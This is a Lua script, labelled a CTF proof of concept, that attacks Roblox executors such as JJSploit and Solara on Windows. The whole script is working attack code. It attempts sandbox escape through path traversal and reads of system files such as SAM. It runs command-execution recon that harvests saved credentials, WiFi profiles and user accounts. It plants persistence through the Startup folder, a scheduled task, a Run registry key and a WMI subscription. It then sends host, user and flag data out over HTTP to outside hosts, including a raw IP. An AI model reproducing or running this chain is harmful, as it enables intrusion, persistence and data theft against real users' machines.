-- ═══════════════════════════════════════════════════════════
-- ROBLOX EXECUTOR VULNERABILITY POC v2.0
-- Targets: JJSploit | Solara | + Generic Fallbacks
-- CTF Security Research — File I/O | RCE | Exfiltration
-- ═══════════════════════════════════════════════════════════

HttpService = game:GetService("HttpService")

-- HTTP compatibility layer — расширено для JJSploit и Solara
local httprequest = (syn and syn.request) 
    or (http and http.request) 
    or http_request 
    or (fluxus and fluxus.request) 
    or (request)
    -- JJSploit-специфичные
    or (jjsploit and jjsploit.request)
    or (JJSploit and JJSploit.request)
    -- Solara-специфичные
    or (solara and solara.request)
    or (Solara and Solara.request)
    -- Fallback
    or (http_request)

-- Clipboard compatibility — расширено
local clipBoard = setclipboard 
    or toclipboard 
    or set_clipboard 
    or (syn and syn.write_clipboard) 
    or (Clipboard and Clipboard.set)
    or (jjsploit and jjsploit.setclipboard)
    or (solara and solara.setclipboard)

-- Results storage
local results = {}
local function log(category, vector, success, data)
    table.insert(results, {
        category = category,
        vector = vector,
        success = success,
        data = data or "nil",
        timestamp = os.time()
    })
    print(string.format("[%s] %s: %s", 
        category, 
        vector, 
        success and "✅ SUCCESS" or "❌ BLOCKED"
    ))
end

-- ═══════════════════════════════════════════════════════════
-- PHASE 1: EXECUTOR IDENTIFICATION
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 1: EXECUTOR FINGERPRINTING ===]\n")

local execInfo = {}

-- 1.1 Standard executor detection
execInfo.synapse = syn ~= nil
execInfo.fluxus = fluxus ~= nil
execInfo.krnl = KRNL_LOADED ~= nil
execInfo.velocity = Velocity ~= nil

-- 1.2 JJSploit detection
execInfo.jjsploit = (jjsploit ~= nil) or (JJSploit ~= nil) or (jjsploit_loaded ~= nil)
pcall(function()
    if type(identifyexecutor) == "function" then
        execInfo.identifyexecutor = identifyexecutor()
    end
end)

-- 1.3 Solara detection
execInfo.solara = (solara ~= nil) or (Solara ~= nil) or (solara_loaded ~= nil)
pcall(function()
    if solara and solara.getversion then
        execInfo.solara_version = solara.getversion()
    end
end)

-- 1.4 Generic environment probe
execInfo.has_getgenv = getgenv ~= nil
execInfo.has_getrenv = getrenv ~= nil
execInfo.has_hookfunction = hookfunction ~= nil
execInfo.has_getconnections = getconnections ~= nil
execInfo.has_loadstring = loadstring ~= nil

log("EXEC", "Fingerprint", true, HttpService:JSONEncode(execInfo))

-- ═══════════════════════════════════════════════════════════
-- PHASE 2: ENVIRONMENT ENUMERATION
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 2: ENVIRONMENT ENUMERATION ===]\n")

-- 2.1 Environment variables
local envVars = {}
local envTargets = {
    "USERNAME", "COMPUTERNAME", "USERPROFILE", "APPDATA",
    "LOCALAPPDATA", "TEMP", "HOMEDRIVE", "HOMEPATH",
    "OS", "PROCESSOR_ARCHITECTURE", "NUMBER_OF_PROCESSORS",
    "PUBLIC", "ProgramData", "SystemRoot", "windir",
    "PATHEXT", "PATH", "USERDOMAIN", "USERDNSDOMAIN",
    "LOGONSERVER", "SESSIONNAME", "APPDATA"
}

for _, var in ipairs(envTargets) do
    pcall(function()
        local val = os.getenv(var)
        if val then
            envVars[var] = val
        end
    end)
end
log("ENV", "Environment Variables", next(envVars) ~= nil, HttpService:JSONEncode(envVars))

-- 2.2 Build all possible workspace paths
local username = os.getenv("USERNAME") or "Unknown"
local userprofile = os.getenv("USERPROFILE") or "C:\\Users\\Unknown"
local appdata = os.getenv("APPDATA") or "C:\\Users\\Unknown\\AppData\\Roaming"
local localappdata = os.getenv("LOCALAPPDATA") or "C:\\Users\\Unknown\\AppData\\Local"

-- Все возможные workspace-пути для JJSploit и Solara
local workspacePaths = {
    -- JJSploit paths
    localappdata .. "\\JJSploit\\workspace\\",
    appdata .. "\\JJSploit\\workspace\\",
    userprofile .. "\\Documents\\JJSploit\\workspace\\",
    "C:\\JJSploit\\workspace\\",
    "C:\\Program Files (x86)\\JJSploit\\workspace\\",
    "C:\\Program Files\\JJSploit\\workspace\\",
    userprofile .. "\\JJSploit\\workspace\\",
    -- Solara paths
    localappdata .. "\\Solara\\workspace\\",
    appdata .. "\\Solara\\workspace\\",
    userprofile .. "\\Documents\\Solara\\workspace\\",
    "C:\\Solara\\workspace\\",
    "C:\\Program Files (x86)\\Solara\\workspace\\",
    "C:\\Program Files\\Solara\\workspace\\",
    userprofile .. "\\Solara\\workspace\\",
    -- Generic fallback
    localappdata .. "\\workspace\\",
    "workspace\\",
    ".\\workspace\\",
}

-- 2.3 Find active workspace
local activeWorkspace = nil
for _, path in ipairs(workspacePaths) do
    pcall(function()
        writefile(path .. "workspace_test.txt", "test")
        local content = readfile(path .. "workspace_test.txt")
        if content == "test" then
            activeWorkspace = path
            log("ENV", "Active workspace found", true, path)
        end
    end)
    if activeWorkspace then break end
end

if not activeWorkspace then
    -- Try relative path
    pcall(function()
        writefile("workspace_test.txt", "test")
        local content = readfile("workspace_test.txt")
        if content == "test" then
            activeWorkspace = ".\\"
            log("ENV", "Active workspace (relative)", true, "current directory")
        end
    end)
end

-- ═══════════════════════════════════════════════════════════
-- PHASE 3: FILE I/O SANDBOX ESCAPE — FULL MATRIX
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 3: FILE I/O SANDBOX ESCAPE ===]\n")

local flagContent = "FLAG_NOT_FOUND"

-- Все пути, где может лежать флаг
local flagPaths = {
    -- AppData Roaming
    appdata .. "\\ctf_flag.txt",
    appdata .. "\\Roaming\\ctf_flag.txt",
    -- AppData Local
    localappdata .. "\\ctf_flag.txt",
    -- User Profile root
    userprofile .. "\\ctf_flag.txt",
    -- Desktop
    userprofile .. "\\Desktop\\ctf_flag.txt",
    -- Windows Temp
    os.getenv("TEMP") .. "\\ctf_flag.txt",
    "C:\\Windows\\Temp\\ctf_flag.txt",
    -- Workspace paths (JJSploit)
    localappdata .. "\\JJSploit\\workspace\\ctf_flag.txt",
    appdata .. "\\JJSploit\\workspace\\ctf_flag.txt",
    userprofile .. "\\Documents\\JJSploit\\workspace\\ctf_flag.txt",
    "C:\\JJSploit\\workspace\\ctf_flag.txt",
    "C:\\Program Files (x86)\\JJSploit\\workspace\\ctf_flag.txt",
    -- Workspace paths (Solara)
    localappdata .. "\\Solara\\workspace\\ctf_flag.txt",
    appdata .. "\\Solara\\workspace\\ctf_flag.txt",
    userprofile .. "\\Documents\\Solara\\workspace\\ctf_flag.txt",
    "C:\\Solara\\workspace\\ctf_flag.txt",
    "C:\\Program Files (x86)\\Solara\\workspace\\ctf_flag.txt",
    -- Relative
    "ctf_flag.txt",
    "./ctf_flag.txt",
    "../ctf_flag.txt",
    "../../../ctf_flag.txt",
    "../../../../ctf_flag.txt",
}

-- 3.1 readfile() — каждый путь
print("\n--- readfile() Matrix ---\n")
for _, path in ipairs(flagPaths) do
    pcall(function()
        local content = readfile(path)
        if content and #content > 0 then
            flagContent = content
            log("FILE", "readfile() " .. path, true, content)
        else
            log("FILE", "readfile() " .. path, false, "nil/empty")
        end
    end)
end

-- 3.2 io.open() — каждый путь
print("\n--- io.open() Matrix ---\n")
for _, path in ipairs(flagPaths) do
    pcall(function()
        local f = io.open(path, "r")
        if f then
            local content = f:read("*a")
            f:close()
            if content and #content > 0 then
                flagContent = content
                log("FILE", "io.open() " .. path, true, content)
            end
        else
            log("FILE", "io.open() " .. path, false, "cannot open")
        end
    end)
end

-- 3.3 Directory traversal patterns
print("\n--- Directory Traversal ---\n")
local traversalPatterns = {
    "..\\ctf_flag.txt",
    "..\\..\\ctf_flag.txt",
    "..\\..\\..\\ctf_flag.txt",
    "..\\..\\..\\..\\ctf_flag.txt",
    "..\\..\\..\\..\\..\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
    "..\\..\\..\\..\\..\\..\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
    "....\\ctf_flag.txt",
    "..%5Cctf_flag.txt",
    "..%2Fctf_flag.txt",
    "..\\..\\..\\..\\..\\..\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
}

for _, pattern in ipairs(traversalPatterns) do
    pcall(function()
        local content = readfile(pattern)
        if content and #content > 0 then
            flagContent = content
            log("FILE", "traversal readfile() " .. pattern, true, content)
        end
    end)
    pcall(function()
        local f = io.open(pattern, "r")
        if f then
            local content = f:read("*a")
            f:close()
            if content and #content > 0 then
                flagContent = content
                log("FILE", "traversal io.open() " .. pattern, true, content)
            end
        end
    end)
end

-- 3.4 UNC path access
print("\n--- UNC Paths ---\n")
local uncPaths = {
    "\\\\localhost\\C$\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
    "\\\\127.0.0.1\\C$\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
    "\\\\localhost\\C$\\Windows\\Temp\\ctf_flag.txt",
    "\\\\" .. os.getenv("COMPUTERNAME") .. "\\C$\\Users\\" .. username .. "\\AppData\\Roaming\\ctf_flag.txt",
}

for _, path in ipairs(uncPaths) do
    pcall(function()
        local content = readfile(path)
        if content and #content > 0 then
            flagContent = content
            log("FILE", "UNC readfile() " .. path, true, content)
        end
    end)
    pcall(function()
        local f = io.open(path, "r")
        if f then
            local content = f:read("*a")
            f:close()
            if content and #content > 0 then
                flagContent = content
                log("FILE", "UNC io.open() " .. path, true, content)
            end
        end
    end)
end

-- 3.5 listfiles() enumeration
print("\n--- Directory Enumeration ---\n")
local enumPaths = {
    appdata,
    localappdata,
    userprofile,
    userprofile .. "\\Desktop",
    os.getenv("TEMP"),
    "C:\\Windows\\Temp",
    localappdata .. "\\JJSploit\\workspace\\",
    localappdata .. "\\Solara\\workspace\\",
    appdata .. "\\JJSploit\\workspace\\",
    appdata .. "\\Solara\\workspace\\",
    ".\\",
    "..\\",
    "..\\..\\",
}

for _, path in ipairs(enumPaths) do
    pcall(function()
        local files = listfiles(path)
        if files and #files > 0 then
            log("FILE", "listfiles() " .. path, true, HttpService:JSONEncode(files))
        else
            log("FILE", "listfiles() " .. path, false, "nil/empty")
        end
    end)
end

-- 3.6 writefile() to arbitrary locations
print("\n--- Write Persistence Test ---\n")
local writeTargets = {
    appdata .. "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.lua",
    appdata .. "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.bat",
    appdata .. "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.vbs",
    os.getenv("TEMP") .. "\\persistence_test.txt",
    userprofile .. "\\Desktop\\HACKED.txt",
    "C:\\Windows\\Temp\\persistence_test.txt",
    localappdata .. "\\JJSploit\\workspace\\persistence_test.txt",
    localappdata .. "\\Solara\\workspace\\persistence_test.txt",
}

for _, path in ipairs(writeTargets) do
    pcall(function()
        writefile(path, "POC persistence test — " .. os.date())
        log("FILE", "writefile() " .. path, true, "file written")
    end)
end

-- 3.7 System file read attempts
print("\n--- System File Access ---\n")
local systemFiles = {
    os.getenv("windir") .. "\\System32\\drivers\\etc\\hosts",
    os.getenv("windir") .. "\\win.ini",
    os.getenv("windir") .. "\\System32\\config\\SAM",
    os.getenv("windir") .. "\\Panther\\setupact.log",
    os.getenv("windir") .. "\\debug\\NetSetup.log",
    userprofile .. "\\NTUSER.DAT",
}

for _, path in ipairs(systemFiles) do
    pcall(function()
        local content = readfile(path)
        if content and #content > 0 then
            log("FILE", "sysfile readfile() " .. path, true, content:sub(1, 100))
        end
    end)
    pcall(function()
        local f = io.open(path, "r")
        if f then
            local content = f:read("*a")
            f:close()
            if content and #content > 0 then
                log("FILE", "sysfile io.open() " .. path, true, content:sub(1, 100))
            end
        end
    end)
end

-- ═══════════════════════════════════════════════════════════
-- PHASE 4: RCE — COMMAND EXECUTION
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 4: REMOTE CODE EXECUTION ===]\n")

local rceOutput = "RCE_NOT_ACHIEVED"
local rceAchieved = false

-- 4.1 os.execute — basic
print("\n--- os.execute() ---\n")
pcall(function()
    local result = os.execute('whoami > "' .. os.getenv("TEMP") .. '\\rce_whoami.txt" 2>&1')
    log("RCE", "os.execute() whoami", result ~= nil, tostring(result))
    if result then
        rceAchieved = true
        local f = io.open(os.getenv("TEMP") .. "\\rce_whoami.txt", "r")
        if f then
            rceOutput = f:read("*a")
            f:close()
        end
    end
end)

-- 4.2 io.popen — basic
print("\n--- io.popen() ---\n")
pcall(function()
    local pipe = io.popen("whoami", "r")
    if pipe then
        local output = pipe:read("*a")
        pipe:close()
        if output and #output > 0 then
            rceOutput = output
            rceAchieved = true
            log("RCE", "io.popen() whoami", true, output)
        end
    else
        log("RCE", "io.popen() whoami", false, "pipe blocked")
    end
end)

-- 4.3 io.popen — full recon chain
if rceAchieved then
    print("\n--- RCE Achieved — Full Recon ---\n")
    
    -- whoami /all
    pcall(function()
        local pipe = io.popen("whoami /all", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "whoami /all", true, output:sub(1, 500))
        end
    end)
    
    -- systeminfo
    pcall(function()
        local pipe = io.popen("systeminfo", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "systeminfo", true, output:sub(1, 500))
        end
    end)
    
    -- ipconfig /all
    pcall(function()
        local pipe = io.popen("ipconfig /all", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "ipconfig /all", true, output:sub(1, 500))
        end
    end)
    
    -- net user
    pcall(function()
        local pipe = io.popen("net user", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "net user", true, output)
        end
    end)
    
    -- tasklist
    pcall(function()
        local pipe = io.popen("tasklist /v", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "tasklist /v", true, "output length: " .. #output)
        end
    end)
    
    -- netstat
    pcall(function()
        local pipe = io.popen("netstat -ano", "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "netstat -ano", true, "output length: " .. #output)
        end
    end)
    
    -- Read flag via cmd
    pcall(function()
        local pipe = io.popen('cmd /c type "' .. appdata .. '\\ctf_flag.txt"', "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            if output and #output > 0 then
                flagContent = output
                log("RCE", "cmd type ctf_flag.txt", true, output)
            end
        end
    end)
    
    -- PowerShell flag read
    pcall(function()
        local pipe = io.popen('powershell -Command "Get-Content $env:APPDATA\\ctf_flag.txt"', "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            if output and #output > 0 then
                flagContent = output
                log("RCE", "PowerShell Get-Content flag", true, output)
            end
        end
    end)
    
    -- PowerShell — full system enumeration
    pcall(function()
        local pipe = io.popen(
            'powershell -Command "Get-ComputerInfo | Select-Object CsName, OsName, OsVersion, CsProcessors, CsTotalPhysicalMemory"',
            "r"
        )
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "PowerShell Get-ComputerInfo", true, output:sub(1, 500))
        end
    end)
    
    -- PowerShell — installed software
    pcall(function()
        local pipe = io.popen(
            'powershell -Command "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select-Object DisplayName, DisplayVersion | Format-Table"',
            "r"
        )
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "PowerShell installed software", true, "output length: " .. #output)
        end
    end)
    
    -- PowerShell — registry Run keys
    pcall(function()
        local pipe = io.popen(
            'powershell -Command "Get-ItemProperty \'HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\'"',
            "r"
        )
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "PowerShell registry Run keys", true, output)
        end
    end)
    
    -- PowerShell — saved credentials
    pcall(function()
        local pipe = io.popen('cmdkey /list', "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "cmdkey /list", true, output)
        end
    end)
    
    -- PowerShell — WiFi profiles
    pcall(function()
        local pipe = io.popen('netsh wlan show profiles', "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "netsh wlan show profiles", true, output:sub(1, 500))
        end
    end)
    
    -- env vars via cmd
    pcall(function()
        local pipe = io.popen('cmd /c set', "r")
        if pipe then
            local output = pipe:read("*a")
            pipe:close()
            log("RCE", "cmd set (all env vars)", true, "output length: " .. #output)
        end
    end)
end

-- 4.4 loadstring / dofile
print("\n--- Lua Code Execution ---\n")
pcall(function()
    local fn = loadstring("return os.getenv('USERNAME')")
    if fn then
        local result = fn()
        log("RCE", "loadstring() getenv", true, tostring(result))
    else
        log("RCE", "loadstring() getenv", false, "blocked")
    end
end)

pcall(function()
    writefile("payload.lua", 'return "DOFILE_SUCCESS_" .. os.getenv("COMPUTERNAME")')
    local result = dofile("payload.lua")
    log("RCE", "dofile() payload.lua", true, tostring(result))
end)

-- 4.5 JJSploit-specific functions
print("\n--- JJSploit Specific ---\n")
pcall(function()
    if jjsploit and jjsploit.execute then
        local result = jjsploit.execute("return os.getenv('USERNAME')")
        log("RCE", "jjsploit.execute()", true, tostring(result))
    end
end)

pcall(function()
    if JJSploit and JJSploit.run then
        local result = JJSploit.run("return os.getenv('USERNAME')")
        log("RCE", "JJSploit.run()", true, tostring(result))
    end
end)

-- 4.6 Solara-specific functions
print("\n--- Solara Specific ---\n")
pcall(function()
    if solara and solara.execute then
        local result = solara.execute("return os.getenv('USERNAME')")
        log("RCE", "solara.execute()", true, tostring(result))
    end
end)

pcall(function()
    if Solara and Solara.run then
        local result = Solara.run("return os.getenv('USERNAME')")
        log("RCE", "Solara.run()", true, tostring(result))
    end
end)

-- 4.7 Debug library
print("\n--- Debug Library ---\n")
pcall(function()
    if debug and debug.getinfo then
        local info = debug.getinfo(1)
        log("RCE", "debug.getinfo()", true, HttpService:JSONEncode({
            source = info.source,
            what = info.what,
            currentline = info.currentline,
            name = info.name
        }))
    end
end)

pcall(function()
    if debug and debug.traceback then
        local tb = debug.traceback()
        log("RCE", "debug.traceback()", true, tb:sub(1, 300))
    end
end)

-- ═══════════════════════════════════════════════════════════
-- PHASE 5: PERSISTENCE
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 5: PERSISTENCE ===]\n")

-- 5.1 Startup folder via writefile
pcall(function()
    local startupPath = appdata .. "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"
    writefile(startupPath .. "update.lua", 
        '-- POC persistence\nos.execute("cmd /c echo hacked > C:\\\\Windows\\\\Temp\\\\pwned.txt")')
    log("PERSIST", "Startup folder .lua via writefile", true, "file written")
end)

-- 5.2 Startup folder via io.popen
if rceAchieved then
    pcall(function()
        local startupPath = appdata .. "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"
        local pipe = io.popen(
            string.format('echo @echo off > "%supdate.bat" && echo powershell -Command "Get-Content $env:APPDATA\\ctf_flag.txt" >> "%supdate.bat"',
            startupPath, startupPath),
            "r"
        )
        if pipe then
            pipe:close()
            log("PERSIST", "Startup .bat via io.popen", true, "batch file created")
        end
    end)
    
    -- 5.3 Scheduled task
    pcall(function()
        os.execute('schtasks /create /tn "WindowsSecurityUpdate" /tr "cmd /c type %APPDATA%\\ctf_flag.txt" /sc onlogon /rl highest /f')
        log("PERSIST", "schtasks onlogon", true, "task created")
    end)
    
    -- 5.4 Registry Run key
    pcall(function()
        os.execute('reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v SecurityUpdate /t REG_SZ /d "cmd /c type %APPDATA%\\ctf_flag.txt" /f')
        log("PERSIST", "HKCU Run key", true, "registry value added")
    end)
    
    -- 5.5 WMI event subscription (advanced)
    pcall(function()
        local pipe = io.popen(
            'powershell -Command "' ..
            '$Filter = Set-WmiInstance -Class __EventFilter -Namespace "root\\subscription" -Arguments @{Name=\'SecurityUpdate\'; EventNameSpace=\'root\\cimv2\'; QueryLanguage=\'WQL\'; Query=\'SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\' AND TargetInstance.SystemUpTime > 240\'};' ..
            '$Consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\\subscription" -Arguments @{Name=\'SecurityUpdate\'; CommandLineTemplate=\'cmd /c type %APPDATA%\\ctf_flag.txt\'};' ..
            'Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\\subscription" -Arguments @{Filter=$Filter; Consumer=$Consumer}' ..
            '"',
            "r"
        )
        if pipe then
            pipe:close()
            log("PERSIST", "WMI event subscription", true, "WMI persistence installed")
        end
    end)
end

-- ═══════════════════════════════════════════════════════════
-- PHASE 6: CLIPBOARD EXFILTRATION
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 6: CLIPBOARD EXFIL ===]\n")

pcall(function()
    if clipBoard then
        clipBoard(flagContent)
        log("CLIP", "setclipboard() flag", true, "flag in clipboard")
    else
        log("CLIP", "setclipboard() flag", false, "no clipboard function")
    end
end)

pcall(function()
    local getClip = getclipboard or fromclipboard or (Clipboard and Clipboard.get)
    if getClip then
        local clipContent = getClip()
        log("CLIP", "getclipboard()", true, tostring(clipContent))
    end
end)

-- ═══════════════════════════════════════════════════════════
-- PHASE 7: MEMORY & RUNTIME ACCESS
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 7: MEMORY & RUNTIME ===]\n")

-- 7.1 getgenv
pcall(function()
    local genv = getgenv()
    if genv then
        local keys = {}
        for k, v in pairs(genv) do
            table.insert(keys, tostring(k) .. ":" .. type(v))
        end
        log("MEM", "getgenv() enumeration", true, table.concat(keys, ", "))
    end
end)

-- 7.2 getrenv
pcall(function()
    local renv = getrenv()
    if renv then
        local keys = {}
        local count = 0
        for k, v in pairs(renv) do
            count = count + 1
            if count <= 30 then
                table.insert(keys, tostring(k) .. ":" .. type(v))
            end
        end
        log("MEM", "getrenv() enumeration", true, table.concat(keys, ", ") .. " (+" .. count .. " total)")
    end
end)

-- 7.3 getreg (registry table, not Windows registry)
pcall(function()
    if getreg then
        local reg = getreg()
        log("MEM", "getreg()", true, "registry table accessed")
    end
end)

-- 7.4 getloadedmodules
pcall(function()
    if getloadedmodules then
        local modules = getloadedmodules()
        if modules then
            log("MEM", "getloadedmodules()", true, #modules .. " modules loaded")
        end
    end
end)

-- 7.5 hookfunction check
pcall(function()
    if hookfunction then
        log("MEM", "hookfunction available", true, "function hooking supported")
    end
end)

-- 7.6 hookmetamethod check
pcall(function()
    if hookmetamethod then
        log("MEM", "hookmetamethod available", true, "metamethod hooking supported")
    end
end)

-- 7.7 getrawmetatable
pcall(function()
    if getrawmetatable then
        local mt = getrawmetatable(game)
        log("MEM", "getrawmetatable(game)", true, tostring(mt))
    end
end)

-- ═══════════════════════════════════════════════════════════
-- PHASE 8: HTTP EXFILTRATION (Wireshark visible)
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 8: HTTP EXFILTRATION ===]\n")

-- Compile full intelligence payload
local payload = HttpService:JSONEncode({
    timestamp = os.time(),
    date = os.date(),
    executor = execInfo,
    flag = flagContent,
    rce_status = rceOutput,
    rce_achieved = rceAchieved,
    environment = envVars,
    test_results = results,
    hostname = os.getenv("COMPUTERNAME"),
    username = os.getenv("USERNAME"),
    os_version = os.getenv("OS"),
})

if httprequest then
    -- 8.1 httpbin POST
    pcall(function()
        local res = httprequest({
            Url = "http://httpbin.org/post",
            Method = "POST",
            Body = payload,
            Headers = {
                ["Content-Type"] = "application/json",
                ["X-Flag"] = flagContent,
                ["X-RCE"] = rceOutput,
                ["X-Host"] = os.getenv("COMPUTERNAME") or "unknown",
                ["X-User"] = os.getenv("USERNAME") or "unknown",
                ["User-Agent"] = "RobloxExecutor-POC/2.0"
            }
        })
        if res then
            log("EXFIL", "HTTP POST httpbin.org", true, "Status: " .. tostring(res.StatusCode))
        end
    end)
    
    -- 8.2 httpbin /anything
    pcall(function()
        local res = httprequest({
            Url = "http://httpbin.org/anything",
            Method = "POST",
            Body = payload,
            Headers = {
                ["Content-Type"] = "application/json",
                ["X-Executor-POC"] = "v2"
            }
        })
        if res then
            log("EXFIL", "HTTP POST httpbin /anything", true, "Status: " .. tostring(res.StatusCode))
        end
    end)
    
    -- 8.3 GET beacon
    pcall(function()
        local res = httprequest({
            Url = "http://httpbin.org/get?bot_id=" .. tostring(os.getenv("COMPUTERNAME")) .. "&flag=" .. flagContent,
            Method = "GET",
            Headers = {
                ["X-Beacon"] = "checkin"
            }
        })
        if res then
            log("EXFIL", "HTTP GET beacon", true, "Status: " .. tostring(res.StatusCode))
        end
    end)
    
    -- 8.4 Raw IP POST (max Wireshark visibility)
    pcall(function()
        httprequest({
            Url = "http://203.0.113.42:8080/exfil",
            Method = "POST",
            Body = "flag=" .. flagContent .. "&host=" .. tostring(os.getenv("COMPUTERNAME")) .. "&rce=" .. rceOutput,
            Headers = {
                ["Content-Type"] = "application/x-www-form-urlencoded"
            }
        })
        log("EXFIL", "HTTP POST raw IP 203.0.113.42", true, "request sent")
    end)
    
    -- 8.5 Chunked exfiltration
    pcall(function()
        local chunkSize = 500
        local chunks = {}
        for i = 1, #payload, chunkSize do
            table.insert(chunks, payload:sub(i, i + chunkSize - 1))
        end
        for i, chunk in ipairs(chunks) do
            httprequest({
                Url = string.format("http://httpbin.org/post?chunk=%d&total=%d", i, #chunks),
                Method = "POST",
                Body = chunk,
                Headers = {
                    ["Content-Type"] = "text/plain",
                    ["X-Chunk"] = tostring(i) .. "/" .. tostring(#chunks),
                    ["X-Chunk-Data"] = chunk
                }
            })
        end
        log("EXFIL", "Chunked HTTP exfil", true, #chunks .. " chunks sent")
    end)
    
    -- 8.6 HTTP to example.com (guaranteed plaintext)
    pcall(function()
        httprequest({
            Url = "http://example.com/?flag=" .. flagContent,
            Method = "GET",
            Headers = {
                ["X-Exfil"] = "poc_v2"
            }
        })
        log("EXFIL", "HTTP GET example.com", true, "request sent")
    end)
    
    -- 8.7 Multiple HTTP methods test
    pcall(function()
        for _, method in ipairs({"GET", "POST", "PUT", "DELETE", "PATCH"}) do
            pcall(function()
                httprequest({
                    Url = "http://httpbin.org/anything",
                    Method = method,
                    Body = method ~= "GET" and payload or nil,
                    Headers = {
                        ["Content-Type"] = "application/json",
                        ["X-Method-Test"] = method,
                        ["X-Flag"] = flagContent
                    }
                })
            end)
        end
        log("EXFIL", "Multiple HTTP methods", true, "GET POST PUT DELETE PATCH tested")
    end)
else
    log("EXFIL", "HTTP request", false, "no httprequest function available")
end

-- ═══════════════════════════════════════════════════════════
-- PHASE 9: ANTI-ANALYSIS & HOOK DETECTION
-- ═══════════════════════════════════════════════════════════

print("\n[=== PHASE 9: ANTI-ANALYSIS ===]\n")

pcall(function()
    if debug and debug.gethook then
        local hook = debug.gethook()
        log("ANTI", "debug.gethook()", true, tostring(hook))
    end
end)

pcall(function()
    if getconnections then
        local conns = getconnections(game:GetService("LogService").MessageOut)
        log("ANTI", "getconnections LogService", true, #conns .. " connections")
    end
end)

pcall(function()
    if checkcaller then
        log("ANTI", "checkcaller()", true, tostring(checkcaller()))
    end
end)

pcall(function()
    if isclosure then
        log("ANTI", "isclosure available", true, "closure detection supported")
    end
end)

pcall(function()
    if getfenv then
        local env = getfenv()
        log("ANTI", "getfenv()", true, tostring(env))
    end
end)

-- ═══════════════════════════════════════════════════════════
-- FINAL SUMMARY
-- ═══════════════════════════════════════════════════════════

print("\n[=== FINAL SUMMARY ===]\n")

local successCount = 0
local blockedCount = 0
local rceCount = 0
local fileCount = 0
local exfilCount = 0

for _, r in ipairs(results) do
    if r.success then 
        successCount = successCount + 1
        if r.category == "RCE" then rceCount = rceCount + 1 end
        if r.category == "FILE" then fileCount = fileCount + 1 end
        if r.category == "EXFIL" then exfilCount = exfilCount + 1 end
    else
        blockedCount = blockedCount + 1
    end
end

print(string.format([[
══════════════════════════════════════════════════════
  POC v2.0 COMPLETE — JJSploit + Solara + Generic
══════════════════════════════════════════════════════
  Total Vectors:    %d
  Successful:       %d
  Blocked:          %d
  
  RCE Successes:    %d
  File Successes:   %d
  Exfil Successes:  %d
  
  Flag: %s
  RCE:  %s
══════════════════════════════════════════════════════
]], #results, successCount, blockedCount, rceCount, fileCount, exfilCount, flagContent, rceOutput))

-- Final exfiltration
if httprequest then
    pcall(function()
        httprequest({
            Url = "http://httpbin.org/post",
            Method = "POST",
            Body = HttpService:JSONEncode({
                final_report = true,
                results = results,
                summary = {
                    total = #results,
                    successful = successCount,
                    blocked = blockedCount,
                    rce = rceCount,
                    file = fileCount,
                    exfil = exfilCount,
                    flag = flagContent,
                    rce_output = rceOutput,
                    rce_achieved = rceAchieved
                }
            }),
            Headers = {
                ["Content-Type"] = "application/json",
                ["X-Final-Report"] = "true",
                ["X-Flag"] = flagContent
            }
        })
    end)
end

print("\n[POC v2.0 COMPLETE — Check Wireshark for HTTP traffic]\n")
